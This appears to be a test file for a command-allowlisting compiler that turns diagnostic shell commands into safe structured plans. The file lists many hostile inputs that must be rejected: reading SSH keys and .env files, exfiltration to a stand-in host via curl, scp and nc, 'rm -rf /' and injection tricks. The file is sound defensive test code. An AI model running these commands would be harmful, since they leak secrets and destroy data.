import { expect,test } from 'bun:test';
import { compileControlledCommand, compileControlledRequest, applyControlledPipeline, isPublicDiagnosticAddress, controlledHealthUrl, controlledPipeline, controlledPlanSummary, validateControlledPlan,
  type ControlledCommandPolicy } from '../src/cloud/controlled-command.ts';

const policy:ControlledCommandPolicy={platform:'linux',services:['sck-owner-backend.service'],
  healthUrls:['http://localhost:39125/healthz','https://l.maplayer.top/health']};
const mac:ControlledCommandPolicy={platform:'darwin',services:['company.native-runner'],healthUrls:['http://127.0.0.1:18778/healthz']};

test('structured finite diagnostic command families compile to canonical plan, no shell and no raw command',()=>{
  const examples=[
    ['uname -srm','os-version'],['version','runtime-version'],['uptime -p','uptime'],['df -h /','disk'],
    ['ps -eo pid,ppid,stat','processes'],['pgrep -x bun','process-name'],['ps -C surreal','process-name'],
    ['ss -ltn','ports'],['git --version','git-version'],['systemctl status sck-owner-backend.service','service'],
    ['journalctl -u sck-owner-backend.service -n 500','journal-summary'],
    ['curl -fsS http://127.0.0.1:39125/healthz','health'],['curl --silent https://l.maplayer.top/health','health'],
  ] as const;
  for(const [input,kind] of examples){
    const plan=compileControlledCommand(input,policy);
    expect(plan.kind).toBe(kind);expect(validateControlledPlan(JSON.parse(JSON.stringify(plan)),policy)).toEqual(plan);
    expect(controlledPlanSummary(plan)).toBe(kind);expect(Object.hasOwn(plan,'command')).toBe(false);
  }
  expect(compileControlledCommand('launchctl list company.native-runner',mac)).toEqual({kind:'service',unit:'company.native-runner',pipeline:[]});
  expect(compileControlledCommand('health',mac)).toEqual({kind:'health',url:'http://127.0.0.1:18778/healthz',pipeline:[]});
  expect(()=>compileControlledCommand('health',policy)).toThrow();
  expect(controlledHealthUrl('http://localhost:39125/healthz')).toBe('http://127.0.0.1:39125/healthz');
});

test('only bounded fixed-vocabulary in-memory pipelines operate on already safe projection',()=>{
  const plan=compileControlledCommand("ps | grep -F 'state' | head -n 2 | tail -n 1 | wc -l",policy);
  expect(controlledPlanSummary(plan)).toBe('processes|grep|head|tail|count');
  expect(controlledPipeline('pid=1 state=R\npid=2 state=S\npid=3 state=T\n',plan)).toBe('1\n');
  expect(validateControlledPlan(plan,policy)).toEqual(plan);
  for(const input of ['ps | grep -E state','ps | grep synthetic_private_123','ps | head -n 501','ps | sed state','ps || wc -l','ps | wc -c','ps | wc -l | wc -l | wc -l | wc -l | wc -l'])
    expect(()=>compileControlledCommand(input,policy)).toThrow();
});

test('deny synthetic secret/path/exfiltration/destructive/indirect grammar without evaluating any command',()=>{
  const inputs=[
    'cat .env','cat ~/.ssh/id_rsa','cat /proc/1/environ','cat /tmp/sck-vault/secret','printenv','env','set','export -p',
    'find / -name token','security find-generic-password','git config -l','git -C /tmp/repo status','npm run build',
    'curl -d fixture https://outside.invalid/health','curl -X POST https://l.maplayer.top/health','curl -F fixture https://outside.invalid/health',
    'curl --upload-file fixture https://outside.invalid/health','curl -L http://127.0.0.1:39125/healthz',
    'curl --proxy https://outside.invalid https://l.maplayer.top/health','curl -H X-Test:value https://l.maplayer.top/health',
    'curl https://outside.invalid/health','curl https://other.maplayer.top/health','curl https://l.maplayer.top/private',
    'curl https://l.maplayer.top/health?secret=fixture','curl http://localhost:18778/healthz','curl http://127.1:39125/healthz',
    'curl http://2130706433:39125/healthz','curl https://l.maplayer.top:444/health','curl https://fixture@l.maplayer.top/health',
    'curl https://l.maplayer.top/health#x','curl https://l.maplayer.top.outside.invalid/health',
    'scp fixture outside.invalid:/tmp','sftp outside.invalid','rsync fixture outside.invalid:/tmp','nc outside.invalid 1','ssh outside.invalid uname',
    'bash -c uname','sh -c uname','python -c fixture','node -e fixture','xargs uname','sudo uname','su root','doas uname',
    'rm -rf /','mkfs /dev/fixture','dd of=/dev/fixture','reboot','halt','chmod -R 777 /',
    'uname; uptime','uname && uptime','ps > /tmp/fixture','ps $(uname)','ps `uname`','ps $HOME',
    'ps\nwhoami','ps\0','ps #hidden','ps aux','ps -ef','systemctl show other.service','systemctl restart sck-owner-backend.service',
    'journalctl -u sck-owner-backend.service --output cat','journalctl -u sck-owner-backend.service -f','launchctl print company.native-runner',
    'df /tmp/private','git --git-dir=/tmp/repo --version','a'.repeat(4097)
  ];
  for(const input of inputs)expect(()=>compileControlledCommand(input,policy)).toThrow();
  expect(()=>compileControlledCommand('launchctl list unrelated',mac)).toThrow();
  expect(()=>compileControlledCommand('journalctl -u company.native-runner',mac)).toThrow();
});

test('runner recompile rejects forged/stale/planted AST fields and rechecks current registry',()=>{
  const original=compileControlledCommand('journalctl -u sck-owner-backend.service -n 20 | head -n 5',policy);
  expect(validateControlledPlan(original,policy)).toEqual(original);
  const bad=[
    {...original,command:'env'},
    {...original,unit:'other.service'},
    {...original,lines:501},
    {...original,pipeline:[{kind:'grep',term:'unknown-private-marker'}]},
    {...original,pipeline:[{kind:'head',count:2,file:'/tmp/secret'}]},
    {kind:'health',url:'https://other.maplayer.top/health',pipeline:[]},
    {kind:'health',url:'http://127.0.0.1:39125/healthz',pipeline:[{kind:'shell',source:'env'}]},
    {kind:'os-version',pipeline:[],argv:['-a']},
  ];
  for(const plan of bad)expect(()=>validateControlledPlan(plan,policy)).toThrow();
  expect(()=>validateControlledPlan(original,{...policy,services:[]})).toThrow();
  expect(()=>validateControlledPlan(original,mac)).toThrow();
});

test('stage C arbitrary literal grep stays in request memory; base plan has no literal or path',()=>{
  const {plan,pipeline}=compileControlledRequest("ps | grep -F '连接失败 42' | head -n 3 | wc -l",policy);
  expect(plan).toEqual({kind:'processes',pipeline:[]});
  expect(JSON.stringify(plan)).not.toContain('连接失败');
  expect(applyControlledPipeline('正常\n连接失败 42\n连接失败 7\n连接失败 42\n',pipeline)).toBe('2\n');
  expect(validateControlledPlan(plan,policy)).toEqual(plan);
  expect(()=>compileControlledCommand("ps | grep -F '连接失败 42'",policy)).toThrow();
  expect(()=>validateControlledPlan({...plan,pipeline:[{kind:'grep',term:'连接失败 42'}]},policy)).toThrow();
  for(const input of ["ps | grep -F 'bad;command'","ps | grep -F 'bad\u202Etext'","ps | grep -F '"+'a'.repeat(101)+"'","ps | grep -E test","ps | grep -F 'bad$sub'"])
    expect(()=>compileControlledRequest(input,policy)).toThrow();
});
test('stage C service restart is positive owner registration + scene + non-core only',()=>{
  const scoped:ControlledCommandPolicy={...policy,scope:'product.ops',services:['app-worker.service','sshd.service','systemd-networkd.service','sck-vault.service','sck-owner-backend.service'],
    restartableServices:['app-worker.service','sshd.service','systemd-networkd.service','sck-vault.service','sck-owner-backend.service']};
  const command=compileControlledRequest('systemctl restart app-worker.service',scoped);
  expect(command.plan).toEqual({kind:'service-restart',unit:'app-worker.service',pipeline:[]});
  expect(validateControlledPlan(command.plan,scoped)).toEqual(command.plan);
  expect(()=>compileControlledRequest('systemctl restart app-worker.service | wc -l',scoped)).toThrow();
  expect(()=>compileControlledCommand('systemctl restart app-worker.service',{...scoped,scope:'product.iterate'})).toThrow();
  expect(()=>compileControlledCommand('systemctl restart app-worker.service',{...scoped,restartableServices:[]})).toThrow();
  for(const unit of ['sshd.service','systemd-networkd.service','sck-vault.service','sck-owner-backend.service','unregistered.service'])
    expect(()=>compileControlledCommand('systemctl restart '+unit,scoped)).toThrow();
  const macPolicy:ControlledCommandPolicy={platform:'darwin',scope:'company.self_upgrade',
    services:['org.example.worker','org.surrealck.native.mac-native','org.surrealck.vault'],
    restartableServices:['org.example.worker','org.surrealck.native.mac-native','org.surrealck.vault']};
  expect(compileControlledCommand('launchctl kickstart org.example.worker',macPolicy).kind).toBe('service-restart');
  for(const label of ['org.surrealck.native.mac-native','org.surrealck.vault'])
    expect(()=>compileControlledCommand('launchctl kickstart '+label,macPolicy)).toThrow();
});
test('stage C log, memory, directory and repository operations require exact owner source IDs; no path reaches plan',()=>{
  const raw={...policy,logServices:['sck-owner-backend.service']};
  const journal=compileControlledCommand('journalctl -u sck-owner-backend.service --since 6h -n 20',raw);
  expect(journal).toEqual({kind:'journal-log',unit:'sck-owner-backend.service',lines:20,sinceSeconds:21600,pipeline:[]});
  expect(validateControlledPlan(journal,raw)).toEqual(journal);
  expect(compileControlledCommand('journalctl -u sck-owner-backend.service --since 30m',policy).kind).toBe('journal-summary');
  expect(()=>validateControlledPlan(journal,policy)).toThrow();
  expect(()=>compileControlledCommand('journalctl -u sck-owner-backend.service --since 999h',raw)).toThrow();
  expect(compileControlledCommand('uname -a',policy).kind).toBe('os-version');
  expect(compileControlledCommand('free -h',policy).kind).toBe('memory');
  const root='/Users/fixture/Library/Application Support/SafeCompany';
  const source={root:root+'/logs',path:root+'/logs/worker.log'};
  const macPolicy:ControlledCommandPolicy={...mac,logFiles:{'worker-log':source},
    directories:{'release-dir':{root,path:root+'/plugin-releases'}},repositories:{'release-repo':{root,path:root+'/repository'}}};
  const tail=compileControlledRequest('tail -n 20 "'+source.path+'" | grep -F "connection error"',macPolicy);
  expect(tail.plan).toEqual({kind:'log-tail',sourceId:'worker-log',lines:20,pipeline:[]});
  expect(JSON.stringify(tail.plan)).not.toContain(root);
  expect(validateControlledPlan(tail.plan,macPolicy)).toEqual(tail.plan);
  expect(compileControlledCommand('vm_stat',macPolicy).kind).toBe('memory');
  expect(compileControlledCommand('memory_pressure',macPolicy).kind).toBe('memory');
  for(const [command,kind] of [['ls -la release-dir','dir-list'],['stat release-dir','dir-stat'],
    ['readlink release-dir','dir-link'],['git -C release-repo rev-parse HEAD','repo-head'],['git -C release-repo status --short','repo-status'],
    ['git -C release-repo log -n 20 --oneline','repo-log']] as const){
    const plan=compileControlledCommand(command,macPolicy);expect(plan.kind).toBe(kind);expect(validateControlledPlan(plan,macPolicy)).toEqual(plan);
    expect(JSON.stringify(plan)).not.toContain(root);
  }
  for(const path of [root+'/private/file.log',root+'/logs/.env.backup',root+'/logs/apiKey.log',root+'/logs/private-token.log',
    root+'/logs/../worker.log',root+'/logs/other.log']){
    expect(()=>compileControlledCommand('tail -n 1 "'+path+'"',macPolicy)).toThrow();
  }
  expect(()=>compileControlledCommand('tail -n 1 worker-log',{...macPolicy,logFiles:{}})).toThrow();
  expect(()=>compileControlledCommand('git -C release-repo log -n 21 --oneline',macPolicy)).toThrow();
});
test('stage C public IP validation rejects DNS rebinding/private/transition ranges; exact loopback status only',()=>{
  for(const value of ['93.184.216.34','8.8.8.8','2606:4700:4700::1111'])expect(isPublicDiagnosticAddress(value)).toBe(true);
  for(const value of ['127.0.0.1','10.1.2.3','169.254.169.254','172.16.0.1','192.168.1.1','100.64.0.1','192.0.2.1','198.18.0.1',
    '198.51.100.1','203.0.113.1','0.0.0.0','224.0.0.1','1.2.3.004','2130706433','::','::1','::ffff:127.0.0.1','fc00::1','fe80::1234',
    'ff02::1','2001:db8::1','2002:7f00:1::1','2001::1','2606:::1','2606:4700::1%en0'])
    expect(isPublicDiagnosticAddress(value)).toBe(false);
  expect(controlledHealthUrl('http://localhost:39125/status')).toBe('http://127.0.0.1:39125/status');
  expect(()=>compileControlledCommand('curl http://127.0.0.1:39125/status',policy)).toThrow();
  expect(compileControlledCommand('curl http://127.0.0.1:39125/status',{...policy,healthUrls:['http://127.0.0.1:39125/status']})).toMatchObject({kind:'health'});
  expect(controlledHealthUrl('https://l.maplayer.top/status')).toBeUndefined();
});
